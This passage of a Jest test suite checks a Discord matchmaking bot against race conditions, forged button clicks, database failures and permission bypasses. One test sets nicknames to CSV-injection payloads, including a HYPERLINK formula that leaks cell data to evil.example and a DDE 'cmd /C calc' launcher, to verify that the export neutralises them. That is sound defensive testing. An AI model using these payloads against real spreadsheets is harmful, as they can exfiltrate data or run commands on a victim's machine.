  it('ready-timeout cycles do not leak channels or timers', async () => {
    const [dodger, friend] = world.players('dodger', 'friend');
    const timersBefore = jest.getTimerCount();
    const channelsBefore = world.discord.guild.channels.cache.size;

    for (let round = 0; round < 12; round++) {
      await joinQueue(duel, [dodger, friend]);
      await world.advance(READY_TIMEOUT_MS + CLOSE_DELAY_MS + MESSAGE_UPDATE_MS);
      // Both are banned from the queues for missing the ready-up: at most an hour.
      await world.advance(LONGEST_BAN_MS);
    }

    expect(world.matches({ state: 'closed', outcome: 'cancelled' })).toHaveLength(12);
    expect(world.channelsUnder('Duel Arena')).toHaveLength(IDLE_CHANNELS);
    expect(world.discord.guild.channels.cache.size).toBe(channelsBefore);
    expect(jest.getTimerCount()).toBe(timersBefore);
    expect(world.channel('duel-results').history).toEqual([]);
    expectNoErrors();
  });

  it('two accounts that ready up and never vote hold three channels for two hours, then everything is released', async () => {
    const match = await startMatch(world, 'duel-1v1', ['squatter-1', 'squatter-2']);

    await world.advance(VOTE_TIMEOUT_MS - 1000);
    expect(world.channelsUnder('Duel Arena')).toHaveLength(IDLE_CHANNELS + 3);
    await world.advance(1000 + CLOSE_DELAY_MS);

    expect(match.doc()).toMatchObject({ state: 'closed', outcome: 'cancelled' });
    expect(world.channelsUnder('Duel Arena')).toHaveLength(IDLE_CHANNELS);
  });

  it('a player cannot hold channels of more than one match at a time, in whatever order they join', async () => {
    const [hog, a, b, c] = world.players('hog', 'a', 'b', 'c');
    await hog.clickIn(queue, 'Join Queue');
    await joinQueue(duel, [hog, a]); // match 1: hog vs a
    const replies = [await hog.clickIn(duel, 'Join Queue'), await hog.clickIn(queue, 'Join Queue')];
    await joinQueue(duel, [b, c]); // must not include hog

    expect(replies.map((reply) => reply.content)).toEqual(Array(2).fill('You are already in a match!'));
    expect(world.matches().filter((doc) => doc.players.includes(hog.id))).toHaveLength(1);
    expect(world.matches()).toHaveLength(2);
    expect(world.playerDoc(hog)?.currentQueues).toEqual([]);
  });

  it('hopping in and out of the queues a hundred times leaves a consistent state and sends no DM', async () => {
    const eve = world.player('eve');
    const replies = [];
    for (let i = 0; i < 50; i++) {
      replies.push(await eve.clickIn(queue, 'Join Queue'));
      replies.push(await eve.clickIn(duel, 'Join Queue'));
      replies.push(await eve.clickIn(queue, 'Leave Queue'));
      replies.push(await eve.clickIn(duel, 'Leave Queue'));
    }

    expect(world.playerDoc(eve)).toMatchObject({ currentQueues: [], currentMatch: null });
    expect(await fillState(queue)).toBe('0/4');
    expect(await fillState(duel)).toBe('0/2');
    expect(eve.dms()).toEqual([]);
    expect(queue.history).toHaveLength(1);
    expect(world.db.docs('Player')).toHaveLength(1);
    expectNoErrors(...replies);
  });

  it('a storm of simultaneous join and leave clicks ends in a state the queue and the database agree on', async () => {
    const eve = world.player('eve');
    const clicks = [];
    for (let i = 0; i < 15; i++) {
      clicks.push(eve.tryClickIn(queue, i % 2 === 0 ? 'Join Queue' : 'Leave Queue'));
      clicks.push(eve.tryClickIn(duel, i % 3 === 0 ? 'Leave Queue' : 'Join Queue'));
    }
    const replies = await Promise.all(clicks);

    const stored: string[] = world.playerDoc(eve)?.currentQueues ?? [];
    expect(new Set(stored).size).toBe(stored.length);
    expect(await fillState(queue)).toBe(stored.includes('duel_2v2') ? '1/4' : '0/4');
    expect(await fillState(duel)).toBe(stored.includes('duel_1v1') ? '1/2' : '0/2');
    // What the bot believes is what it acts on: the answer to the next click matches the stored state.
    expect((await eve.clickIn(queue, 'Leave Queue')).content).toBe(
      stored.includes('duel_2v2') ? 'You left the Duel 2v2 queue!' : 'You are not in this queue!',
    );
    expect(replies.flatMap((reply) => reply.errors)).toEqual([]);
  });

  it('a player cannot fill a queue alone by clicking join many times at once', async () => {
    const eve = world.player('eve');

    const replies = await Promise.all(Array.from({ length: 8 }, () => eve.tryClickIn(duel, 'Join Queue')));

    expect(replies.filter((reply) => reply.content === 'You joined the Duel 1v1 queue!')).toHaveLength(1);
    expect(world.matches()).toEqual([]);
    expect(world.playerDoc(eve)?.currentQueues).toEqual(['duel_1v1']);
    expect(await fillState(duel)).toBe('1/2');
  });

  it('a storm of ready clicks from one player counts once and does not start the match', async () => {
    const match = await findMatch(world, 'duel-2v2', FOUR);
    const [eager] = match.players;

    const replies = await Promise.all(Array.from({ length: 20 }, () => eager.tryClickIn(match.channel, 'Ready Up!')));

    expect(match.doc()).toMatchObject({ state: 'ready_up', readyPlayers: [eager.id] });
    expect(replies.every((reply) => reply.acknowledged)).toBe(true);
    expectNoErrors(...replies);
  });

  it('leaving at the very moment the queue fills leaves nobody both in the match and in a queue', async () => {
    const [a, b, c, d, e] = world.players('a', 'b', 'c', 'd', 'e');
    await joinQueue(queue, [a, b, c]);
    await joinQueue(duel, [a]);

    await Promise.all([
      d.tryClickIn(queue, 'Join Queue'),
      a.tryClickIn(queue, 'Leave Queue'),
      a.tryClickIn(duel, 'Leave Queue'),
      b.tryClickIn(duel, 'Join Queue'),
      e.tryClickIn(queue, 'Join Queue'),
    ]);
    await world.advance(MESSAGE_UPDATE_MS);

    for (const player of [a, b, c, d, e]) {
      const doc = world.playerDoc(player)!;
      if (doc.currentMatch) expect(doc.currentQueues).toEqual([]);
      const inMatches = world.matches().filter((match) => match.players.includes(player.id));
      expect(inMatches.map((match) => match.matchId)).toEqual(doc.currentMatch ? [doc.currentMatch] : []);
    }
    for (const match of world.matches()) expect(new Set(match.players).size).toBe(match.players.length);
  });

  it('joining a second queue at the very moment the first one finds a match does not end in two matches', async () => {
    const [a, b, c] = world.players('a', 'b', 'c');
    await a.clickIn(duel, 'Join Queue');
    await joinQueue(queue, [c]);

    // b completes the 1v1 with a; at the same time a and b pile into the 2v2 queue.
    await Promise.all([
      b.tryClickIn(duel, 'Join Queue'),
      a.tryClickIn(queue, 'Join Queue'),
      b.tryClickIn(queue, 'Join Queue'),
      a.tryClickIn(queue, 'Join Queue'),
    ]);
    await world.advance(MESSAGE_UPDATE_MS);

    expect(world.matches()).toHaveLength(1);
    for (const player of [a, b]) {
      expect(world.playerDoc(player)).toMatchObject({ currentQueues: [], currentMatch: world.matches()[0].matchId });
    }
    expect(await fillState(queue)).toBe('1/4');
  });

  /** The queue is shutting down and telling `waiting` about it (a DM); meanwhile `late` clicks "Join Queue". */
  async function joinDuringShutdown(waiting: ScriptedPlayer, late: ScriptedPlayer): Promise<InteractionResult> {
    await waiting.clickIn(duel, 'Join Queue');
    const gate = world.discord.pause('user.send');
    const shutdown = world.shutdownBot();
    await gate.reached;
    const click = late.tryClickIn(duel, 'Join Queue');
    await world.settle();
    gate.release();
    const reply = await click;
    await shutdown;
    return reply;
  }

  // The queue refuses clicks from the moment its shutdown starts, and the waiting players are removed before they are
  // told about it by DM: a join while those DMs go out must not fill the queue.
  it('a join click during a graceful shutdown does not start a match that outlives the bot', async () => {
    const [a, b] = world.players('a', 'b');
    const reply = await joinDuringShutdown(a, b);

    expect(reply.content).toBe('The bot is restarting. Please join again once it is back up.');
    expect(world.matches()).toEqual([]);
    expect(world.channelsUnder('Duel Arena')).toHaveLength(IDLE_CHANNELS);
    expect(world.playerDoc(a)?.currentQueues).toEqual([]);
    expect(world.playerDoc(b)?.currentQueues).toEqual([]);
    expect(a.dms().map((dm) => dm.text)).toEqual([
      "The bot is restarting — you've been removed from the **Duel 1v1** queue. Please re-join once it's back up.",
    ]);
    expect(b.dms()).toEqual([]);
  });

  it('whatever a click during the shutdown left behind is cleaned up by the next boot', async () => {
    const [a, b] = world.players('a', 'b');
    await joinDuringShutdown(a, b);

    await world.boot();
    await world.advance(MESSAGE_UPDATE_MS);

    expect(world.channelsUnder('Duel Arena')).toHaveLength(IDLE_CHANNELS);
    expect(world.matches().filter((match) => !['closed', 'cancelled'].includes(match.state))).toEqual([]);
    for (const player of [a, b]) {
      expect(world.playerDoc(player)).toMatchObject({ currentQueues: [], currentMatch: null });
      expect((await player.clickIn(queue, 'Join Queue')).content).toBe('You joined the Duel 2v2 queue!');
    }
  });

  // A match that is force-closed by the shutdown still runs its auto-join (match_handler.ts runClose), but the queue
  // no longer takes anybody back once its shutdown has started.
  it('players who registered for auto-join are not matched again by a graceful shutdown', async () => {
    const match = await startMatch(world, 'duel-1v1', ['alice', 'bob']);
    await decide(match, 'Red');
    for (const player of match.players) await player.clickIn(match.channel, 'Auto-join');

    await world.shutdownBot();

    expect(world.matches()).toHaveLength(1);
    expect(world.channelsUnder('Duel Arena')).toHaveLength(IDLE_CHANNELS);
    for (const player of match.players)
      expect(world.playerDoc(player)).toMatchObject({ currentQueues: [], currentMatch: null });
  });

  // The LFG role buttons run outside the mutex of join and leave (queue.ts setupInteractionHandlers): while one role
  // update is in flight (slow Discord, or the role endpoint rate limited by someone toggling the role), the others
  // can still join and leave that queue.
  it('a slow LFG role update for one player does not hold up the others joining the queue', async () => {
    const [eve, alice] = world.players('eve', 'alice');
    const gate = world.discord.pause('member.roles.add');
    const toggle = eve.tryClickIn(duel, 'Enable LFG');
    await gate.reached;

    const join = alice.tryClickIn(duel, 'Join Queue');
    await world.advance(5000);
    const queuedMeanwhile = world.playerDoc(alice)?.currentQueues;
    gate.release();
    await Promise.all([toggle, join]);

    expect(queuedMeanwhile).toEqual(['duel_1v1']);
  });

  it('a double click on the LFG button is answered click by click and gives the role once', async () => {
    const eve = world.player('eve');
    const gate = world.discord.pause('member.roles.add');
    const first = eve.tryClickIn(duel, 'Enable LFG');
    await gate.reached;
    const second = eve.tryClickIn(duel, 'Enable LFG');
    await world.settle();
    gate.release();

    const replies = await Promise.all([first, second]);

    expect(replies.map((reply) => reply.content)).toEqual([
      '🚀 Notifications Enabled!',
      'You already have LFG notifications enabled!',
    ]);
    expect([...eve.member!.roles.cache.values()].filter((role: any) => role.name === 'duel-lfg')).toHaveLength(1);
    expectNoErrors(...replies);
  });

  // Two colluding accounts ready up, vote to cancel and auto-join in a loop. Without a limit every round took ~11
  // seconds and cost three channel creations and deletions, two DMs and a post in the public results channel -
  // unbounded channel churn against Discord's rate limits (which stall the matchmaking of every gamemode, as it runs
  // under one global mutex) and a spammed results channel. Now a cancelled match puts its players on a one-minute
  // cooldown, which the auto-join does not get around, and cancelled matches are not posted to the results channel.
  it('two accounts cannot churn through matches in a cancel and auto-join loop: each round costs them a minute', async () => {
    let match = await startMatch(world, 'duel-1v1', ['alt-one', 'alt-two']);
    const [one, two] = match.players;
    const started = Date.now();
    let refusals = 0;

    // Three minutes of looping as fast as the bot lets them: auto-join, and a join click every five seconds.
    while (Date.now() - started < 3 * MINUTE_MS) {
      await vote(match, match.players, 'Cancel Match');
      const cancelledAt = Date.now();
      await world.advance(MESSAGE_UPDATE_MS);
      for (const player of match.players) await player.clickIn(match.channel, 'Auto-join');
      await passCloseDelay();
      // The auto-join was skipped: no new match, nobody waiting.
      expect(world.matches({ state: 'closed' })).toHaveLength(world.matches().length);
      expect(await fillState(duel)).toBe('0/2');

      for (;;) {
        const replies = [await one.clickIn(duel, 'Join Queue'), await two.clickIn(duel, 'Join Queue')];
        if (replies.every((reply) => reply.content === 'You joined the Duel 1v1 queue!')) break;
        expect(replies.map((reply) => reply.content)).toEqual(
          Array(2).fill(cancelCooldownRefusal(cancelledAt + CANCEL_COOLDOWN_MS)),
        );
        expect(Date.now()).toBeLessThan(cancelledAt + CANCEL_COOLDOWN_MS);
        refusals++;
        await world.advance(5000);
      }
      match = matchOf(world, one);
      await readyUp(world, match);
    }

    // Nothing of it shows in the public results channel.
    expect(world.channel('duel-results').history).toEqual([]);
    // It used to be 16 matches in three minutes.
    expect(world.matches().length).toBeLessThanOrEqual(4);
    expect(refusals).toBeGreaterThan(20);
    // Cancelling is not a missed ready-up: the cooldown does not grow and nothing is counted.
    expect(penaltyOf(world, one)).toMatchObject({ misses: 0, reason: 'match_cancelled' });
    expectNoErrors();
  });

  it('clicking every button during the close delay does not keep the match channel alive', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    await decide(match, 'Red');
    const message = match.channel.history[0];
    const [squatter] = match.players;

    // decide() already used up one second of the ten.
    for (let second = 1; second < CLOSE_DELAY_MS / 1000; second++) {
      await forge(squatter, `refresh_match_${match.id}`, message);
      await forge(squatter, `autojoin_queue_${match.id}`, message);
      await forge(squatter, `vote_cancel_${match.id}`, message);
      await world.advance(1000);
    }

    expect(match.channel.deleted).toBe(true);
    expect(match.doc().state).toBe('closed');
    expect(world.channelsUnder('Duel Arena')).toHaveLength(IDLE_CHANNELS);
  });

  it('a player who cannot be DMed does not block the match or the others', async () => {
    const shy = world.player('shy', { dmsOpen: false });
    const bob = world.player('bob');
    for (let round = 0; round < 3; round++) {
      await joinQueue(duel, [shy, bob]);
      await world.advance(READY_TIMEOUT_MS + CLOSE_DELAY_MS + MESSAGE_UPDATE_MS);
      // Nobody readied up, so both sit out their queue ban before the next round.
      await world.advance(LONGEST_BAN_MS);
    }

    expect(world.matches({ state: 'closed' })).toHaveLength(3);
    expect(world.playerDoc(bob)).toMatchObject({ currentQueues: [], currentMatch: null });
    expect(world.channelsUnder('Duel Arena')).toHaveLength(IDLE_CHANNELS);
  });

  it('a player who leaves the server while waiting does not break the queue for the others', async () => {
    const [ghost, a, b, c] = world.players('ghost', 'a', 'b', 'c');
    await ghost.clickIn(duel, 'Join Queue');
    ghost.leaveGuild();

    await a.tryClickIn(duel, 'Join Queue');
    await world.advance(READY_TIMEOUT_MS + CLOSE_DELAY_MS + MESSAGE_UPDATE_MS);
    // Whatever happened to the match with the ghost, the next two players get an ordinary match.
    await joinQueue(duel, [b, c]);

    expect(world.playerDoc(a)).toMatchObject({ currentMatch: null });
    expect(matchOf(world, b).doc()).toMatchObject({ state: 'ready_up', players: expect.arrayContaining([b.id, c.id]) });
    expect(world.channelsUnder('Duel Arena')).toHaveLength(IDLE_CHANNELS + 3);
  });

  it('a player who leaves the server in the middle of a match only costs the others the vote timeout', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    const [quitter, ...others] = match.players;
    quitter.leaveGuild();

    await vote(match, others, 'Red Wins');
    await passCloseDelay();

    // Three of four still decide; the player who left is rated like everyone else.
    expect(match.doc()).toMatchObject({ state: 'closed', outcome: 'completed', winningTeam: 1 });
    expect(world.ratings()).toHaveLength(4);
    expect(world.channelsUnder('Duel Arena')).toHaveLength(IDLE_CHANNELS);
  });
});

describe('auto-join', () => {
  let match: RunningMatch;

  beforeEach(async () => {
    match = await startMatch(world, 'duel-2v2', FOUR);
    await decide(match, 'Red');
  });

  it('a storm of auto-join clicks queues the player at most once', async () => {
    const [odd, even] = match.players;

    const replies = await Promise.all([
      ...Array.from({ length: 7 }, () => odd.tryClickIn(match.channel, 'Auto-join')),
      ...Array.from({ length: 8 }, () => even.tryClickIn(match.channel, 'Auto-join')),
    ]);
    await passCloseDelay();

    expect(world.playerDoc(odd)?.currentQueues).toEqual(['duel_2v2']);
    expect(world.playerDoc(even)?.currentQueues).toEqual([]);
    expect(await fillState()).toBe('1/4');
    expectNoErrors(...replies);
  });

  it('an auto-join click that arrives after the match closed does not queue the player', async () => {
    const [late] = match.players;
    const message = match.channel.history[0];
    await passCloseDelay();

    const reply = await forge(late, `autojoin_queue_${match.id}`, message);
    const replayed = await forge(late, `autojoin_queue_${match.id}`);
    await passCloseDelay();

    expect([reply.acknowledged, replayed.acknowledged]).toEqual([false, false]);
    expect(world.playerDoc(late)?.currentQueues).toEqual([]);
    expectNoErrors(reply, replayed);
  });

  it('an auto-join click that races the close is either honoured or refused, never half done', async () => {
    const [racer] = match.players;
    await world.advance(CLOSE_DELAY_MS - MESSAGE_UPDATE_MS - 1);

    const click = forge(racer, `autojoin_queue_${match.id}`, match.channel.history[0]);
    await world.advance(1);
    const reply = await click;
    await passCloseDelay();

    const queued = world.playerDoc(racer)?.currentQueues.includes('duel_2v2');
    expect(reply.content).toBe(
      queued
        ? '✅ Added to auto-join list! You will automatically rejoin the queue when this match closes.'
        : 'Auto-join is only available once the match has ended.',
    );
    expect(await fillState()).toBe(queued ? '1/4' : '0/4');
    expect(world.playerDoc(racer)?.currentMatch).toBeNull();
  });

  it('auto-join plus a manual join of both queues right after the close gives one queue entry each, one match', async () => {
    const [keen] = match.players;
    await keen.clickIn(match.channel, 'Auto-join');
    await world.advance(CLOSE_DELAY_MS);

    const replies = [await keen.clickIn(queue, 'Join Queue'), await keen.clickIn(duel, 'Join Queue')];
    await world.player('eve').clickIn(duel, 'Join Queue');

    expect(replies.map((reply) => reply.content)).toEqual([
      'You are already in this queue!',
      'You joined the Duel 1v1 queue!',
    ]);
    expect(world.matches().filter((doc) => doc.players.includes(keen.id))).toHaveLength(2);
    expect(world.playerDoc(keen)).toMatchObject({ currentQueues: [], currentMatch: matchOf(world, keen).id });
    expect(await fillState()).toBe('0/4');
  });

  it('a player who registered for auto-join and then left the server does not break the next match', async () => {
    const [ghost, ...others] = match.players;
    for (const player of match.players) await player.clickIn(match.channel, 'Auto-join');
    ghost.leaveGuild();

    await passCloseDelay();
    await world.advance(READY_TIMEOUT_MS + CLOSE_DELAY_MS + MESSAGE_UPDATE_MS);

    // Whatever became of the match with the ghost: nobody is stuck and nothing is left behind.
    for (const player of others) expect(world.playerDoc(player)).toMatchObject({ currentMatch: null });
    expect(world.channelsUnder('Duel Arena')).toHaveLength(IDLE_CHANNELS);
    expect(world.matches().filter((doc) => !['closed'].includes(doc.state))).toEqual([]);
  });
});

describe('state corruption when the database misbehaves', () => {
  // EXPLOIT (players.ts addPlayerToQueue): the queue is added in memory before the database write. When the write
  // fails the player is told that joining failed, but the bot has them in the queue and matches them.
  it('a join that fails in the database does not leave the player in the queue behind their back', async () => {
    const [alice, bob] = world.players('alice', 'bob');
    await alice.clickIn(duel, 'Join Queue');
    await alice.clickIn(duel, 'Leave Queue');
    world.db.failNext('Player.updateOne');

    const reply = await alice.tryClickIn(duel, 'Join Queue');
    await bob.clickIn(duel, 'Join Queue');

    expect(reply.content).toBe('An error occurred while joining the queue.');
    // alice was told that she did not join: she must not be matched.
    expect(world.matches()).toEqual([]);
    expect(await fillState(duel)).toBe('1/2');
  });

  // EXPLOIT (players.ts removePlayerFromQueue): the queue is removed in memory before the database write. When the
  // write fails the player is told that leaving failed, yet they are out of the queue while the database (and what a
  // restart-safe reader would see) still has them in it.
  it('a leave that fails in the database does not leave the player out of the queue behind their back', async () => {
    const [alice, bob] = world.players('alice', 'bob');
    await alice.clickIn(duel, 'Join Queue');
    world.db.failNext('Player.updateOne');

    const reply = await alice.tryClickIn(duel, 'Leave Queue');

    expect(reply.content).toBe('An error occurred while leaving the queue.');
    // alice was told that leaving failed: what the bot shows and does must match what is stored.
    expect(world.playerDoc(alice)?.currentQueues).toEqual(['duel_1v1']);
    expect(await fillState(duel)).toBe('1/2');
    await bob.clickIn(duel, 'Join Queue');
    expect(world.matches()).toHaveLength(1);
  });

  it('a database failure while a match closes does not keep its players locked', async () => {
    const match = await startMatch(world, 'duel-1v1', ['alice', 'bob']);
    await decide(match, 'Red');
    await world.advance(CLOSE_DELAY_MS - MESSAGE_UPDATE_MS - 100);
    for (let i = 0; i < 6; i++) world.db.failNext('Player.updateOne');

    await world.advance(100 + MESSAGE_UPDATE_MS);

    expect(match.channel.deleted).toBe(true);
    for (const player of match.players) {
      expect((await player.clickIn(duel, 'Join Queue')).content).not.toBe('You are already in a match!');
    }
  });

  it('a database failure while the queue fills does not lock anyone in a match that does not exist', async () => {
    const players = world.players(...FOUR);
    await joinQueue(queue, players.slice(0, 3));
    await players[3].clickIn(duel, 'Join Queue'); // make the fourth player known before the failure
    await players[3].clickIn(duel, 'Leave Queue');
    world.db.failNext('Player.updateOne'); // the join itself
    world.db.failNext('Match.save');

    await players[3].tryClickIn(queue, 'Join Queue');
    world.db.failNext('Match.save');
    await players[3].tryClickIn(queue, 'Join Queue');
    await world.advance(MESSAGE_UPDATE_MS);

    expect(world.channelsUnder('Duel Arena')).toHaveLength(IDLE_CHANNELS);
    for (const player of players) {
      expect(world.playerDoc(player)?.currentMatch ?? null).toBeNull();
      expect((await player.clickIn(duel, 'Join Queue')).content).not.toBe('You are already in a match!');
      await player.tryClickIn(duel, 'Leave Queue');
    }
  });

  it('players who keep clicking while the database hangs are not matched twice once it recovers', async () => {
    const players = world.players(...FOUR);
    await joinQueue(queue, players.slice(0, 3));
    const gate = world.db.pause('Match.save');

    const filling = players[3].tryClickIn(queue, 'Join Queue');
    await gate.reached;
    const impatient = players.flatMap((player) => [
      player.tryClickIn(queue, 'Join Queue'),
      player.tryClickIn(duel, 'Join Queue'),
    ]);
    await world.advance(2000);
    gate.release();
    await filling;
    await Promise.all(impatient);
    await world.advance(MESSAGE_UPDATE_MS);

    for (const player of players) {
      expect(world.matches().filter((doc) => doc.players.includes(player.id))).toHaveLength(1);
      expect(world.playerDoc(player)?.currentQueues).toEqual([]);
    }
    expect(await fillState(duel)).toBe('0/2');
  });
});

describe('permissions and information', () => {
  it('nobody outside a match sees its channels, not even players of a parallel match', async () => {
    const mine = await startMatch(world, 'duel-1v1', ['alice', 'bob']);
    const theirs = await startMatch(world, 'duel-2v2', ['carol', 'dave', 'erin', 'frank']);
    const eve = world.player('eve');

    const theirChannels = [theirs.channel, ...world.voiceChannels(new RegExp(theirs.id.slice(0, 8)))];
    expect(theirChannels).toHaveLength(3);
    for (const spy of [eve, ...mine.players]) {
      for (const channel of theirChannels) expect(spy.canSee(channel)).toBe(false);
    }
    // The full match id (needed to forge a button) is only on messages inside the match channel.
    const publicText = ['duel-results', 'duel-leaderboard', 'duel-2v2', 'duel-lfg']
      .flatMap((name) => world.channel(name).history)
      .map((message) => `${message.text} ${message.buttons.map((button) => button.customId).join(' ')}`)
      .join('\n');
    expect(publicText).not.toContain(theirs.id);
    expect(eve.dms()).toEqual([]);
  });

  it('the result announcement and the DMs do not reveal the full match id either', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    await decide(match, 'Red');
    await passCloseDelay();

    const publicText = ['duel-results', 'duel-leaderboard', 'duel-2v2']
      .flatMap((name) => world.channel(name).history)
      .map((message) => message.text)
      .join('\n');
    expect(publicText).toContain(match.id.slice(0, 8));
    expect(publicText).not.toContain(match.id);
  });

  it('a player locked in a match cannot be put into a queue by an outsider, and cannot join one themselves', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    const [locked] = match.players;

    const replies = [await forge(locked, 'join_queue_duel_1v1'), await forge(locked, 'join_queue_duel_2v2')];

    expect(replies.map((reply) => reply.content)).toEqual(Array(2).fill('You are already in a match!'));
    expect(world.playerDoc(locked)?.currentQueues).toEqual([]);
  });

  it('the LFG button only ever grants the ping role, however it is clicked', async () => {
    const eve = world.player('eve');
    const before = eve.member!.roles.cache.size;

    await Promise.all([
      eve.tryClickIn(queue, 'Enable LFG'),
      eve.tryClickIn(duel, 'Enable LFG'),
      eve.tryClickIn(queue, 'Enable LFG'),
    ]);
    await forge(eve, 'ping_role_add_admin');
    await forge(eve, 'ping_role_add_duel');

    const gained = [...eve.member!.roles.cache.values()].map((role: any) => role.name);
    expect(gained.filter((name) => name === 'duel-lfg')).toHaveLength(1);
    expect(eve.member!.roles.cache.size).toBe(before + 1);
    expect(eve.member!.permissions.has('Administrator')).toBe(false);
  });

  // Discord enforces default_member_permissions, but a server admin can override them per command in the integration
  // settings (or grant them by accident). The bot checks the permission itself (bot.ts handleSlashCommand), so that
  // not just any member can then disable queues and change map pools. Defence in depth; see also commands.test.ts.
  it('refuses the queue admin commands from a non-admin even when Discord delivers them', async () => {
    const eve = world.player('eve');
    await world.player('alice').clickIn(queue, 'Join Queue');

    const replies = [
      await eve.trySlash('queue_disable', { in: queue, force: true }),
      await eve.trySlash('queue_set_algorithm', { in: queue, force: true, options: { algorithm: 'random teams' } }),
      await eve.trySlash('queue_map_add', { in: queue, force: true, options: { map: 'eves_map' } }),
    ];
    await world.advance(MESSAGE_UPDATE_MS);

    expect(queue.history[0].findButton('Join Queue')?.disabled).toBe(false);
    expect(fields(queue.history[0])).toMatchObject({ 'Players in Queue': '1/4', Algorithm: 'fair teams' });
    expect(queue.history[0].text).not.toContain('eves_map');
    expect(replies.map((reply) => reply.ephemeral)).toEqual([true, true, true]);
  });

  // As above; the export would hand every player's Discord id, name and rating to whoever gets the command through.
  it('refuses the export commands from a non-admin even when Discord delivers them', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    await decide(match, 'Red');
    await passCloseDelay();

    const reply = await world.player('eve').trySlash('export_matches', {
      in: world.channel('duel-leaderboard'),
      force: true,
    });

    expect(reply.files).toEqual([]);
  });

  // A player sets a server nickname that starts with = + - or @. Unescaped in the CSV that an admin exports and opens
  // in a spreadsheet it would be evaluated as a formula (commands/export.ts neutraliseFormula).
  it('a nickname that is a spreadsheet formula is neutralised in the CSV export', async () => {
    world.player('alice', { nickname: '=HYPERLINK("http://evil.example/?"&A1,"click")' });
    world.player('bob', { nickname: "@SUM(1+1)*cmd|' /C calc'!A0" });
    world.player('carol', { nickname: '+1+1' });
    world.player('dave', { nickname: '-2+3' });
    const match = await startMatch(world, 'duel-2v2', FOUR);
    await decide(match, 'Red');
    await passCloseDelay();

    const reply = await world.admin().slash('export_players', { in: world.channel('duel-leaderboard') });
    const csv = reply.files[0].data.toString('utf-8');

    // No cell may start with a character that makes Excel / Sheets evaluate it (OWASP "CSV injection").
    const cells = csv
      .trimEnd()
      .split('\n')
      .slice(1)
      .map((line) => line.replace(/^\d+,/, ''));
    for (const cell of cells) expect(cell).not.toMatch(/^"?[=+\-@]/);
  });
});

describe('leaderboard buttons', () => {
  it('a storm of history and tierlist clicks is answered click by click, privately and without errors', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    await decide(match, 'Red');
    await passCloseDelay();
    const leaderboard = world.channel('duel-leaderboard');
    const [spammer] = match.players;

    const replies = await Promise.all(
      Array.from({ length: 30 }, (_, index) =>
        spammer.tryClickIn(leaderboard, ['Show My History', 'Tierlist', 'Show My Rank'][index % 3]),
      ),
    );

    expect(replies.every((reply) => reply.acknowledged && !reply.thinking && reply.ephemeral)).toBe(true);
    expect(leaderboard.history).toHaveLength(1);
    expect(spammer.dms()).toHaveLength(1); // only the match history entry
    expectNoErrors(...replies);
  });

  it('the leaderboard buttons of a stopped bot and of gamemodes that do not exist are dead', async () => {
    const eve = world.player('eve');
    const unknown = await forge(eve, 'show_rank_nosuchmode');
    const prototype = await forge(eve, 'show_history_toString');
    await world.shutdownBot();
    const stopped = await forge(eve, 'show_rank_duel');

    expect([unknown.acknowledged, prototype.acknowledged, stopped.delivered]).toEqual([false, false, false]);
  });

  it('a player sees only their own rank and history, whichever button id they send', async () => {
    const match = await startMatch(world, 'duel-2v2', FOUR);
    await decide(match, 'Red');
    await passCloseDelay();
    const eve = world.player('eve');

    const rank = await forge(eve, 'show_rank_duel');
    const history = await forge(eve, 'show_history_duel');

    expect(rank.content).toMatch(/haven't played any matches/);
    expect(history.content).toMatch(/haven't played any matches/);
    expect(history.files).toEqual([]);
  });
});

describe('across gamemodes', () => {
  const TWO_MODES = [
    {
      id: 'alpha',
      pingRole: 'alpha-lfg',
      displayName: 'Alpha',
      queues: [
        {
          id: 'alpha_1v1',
          displayName: 'Alpha 1v1',
          mapPool: ['a1'],
          playerCount: 2,
          matchmakingAlgorithm: 'random teams',
        },
      ],
    },
    {
      id: 'beta',
      pingRole: 'beta-lfg',
      displayName: 'Beta',
      queues: [
        {
          id: 'beta_1v1',
          displayName: 'Beta 1v1',
          mapPool: ['b1'],
          playerCount: 2,
          matchmakingAlgorithm: 'random teams',
        },
      ],
    },
  ];

  beforeEach(async () => {
    await world.dispose();
    world = await World.start({ gamemodes: TWO_MODES as any });
    queue = world.channel('alpha-1v1');
    duel = world.channel('beta-1v1');
  });

  it('a player in a match of one gamemode cannot press the buttons of a match in another gamemode', async () => {
    const alpha = await startMatch(world, 'alpha-1v1', ['alice', 'bob']);
    const beta = await startMatch(world, 'beta-1v1', ['carol', 'dave']);

    const replies = [];
    for (const player of alpha.players) replies.push(await forge(player, `vote_team1_${beta.id}`));
    for (const player of alpha.players) replies.push(await forge(player, `vote_cancel_${beta.id}`));

    expect(new Set(replies.map((reply) => reply.content))).toEqual(new Set(['You are not in this match!']));
    expect(beta.doc()).toMatchObject({ state: 'in_progress', votes: { team1: [], cancel: [] } });
    for (const player of alpha.players) expect(player.canSee(beta.channel)).toBe(false);
  });

  it('a player cannot be in matches of two gamemodes at once', async () => {
    const [hog, a, b] = world.players('hog', 'a', 'b');
    await hog.clickIn(queue, 'Join Queue');
    await hog.clickIn(duel, 'Join Queue');

    await a.clickIn(queue, 'Join Queue'); // alpha match: hog vs a
    await b.clickIn(duel, 'Join Queue'); // must not match hog again

    expect(world.matches()).toHaveLength(1);
    expect(world.playerDoc(hog)?.currentQueues).toEqual([]);
    expect((await hog.clickIn(duel, 'Join Queue')).content).toBe('You are already in a match!');
    expect(await fillState(duel)).toBe('1/2');
  });

  it('a result in one gamemode does not touch the ratings of the other', async () => {
    const alpha = await startMatch(world, 'alpha-1v1', ['alice', 'bob']);
    await decide(alpha, 'Red');
    await passCloseDelay();

    expect(world.ratings().every((row) => row.gamemode === 'alpha')).toBe(true);
    const rank = await forge(alpha.players[0], 'show_rank_beta');
    expect(rank.content).toMatch(/haven't played any matches in Beta/);
  });
});
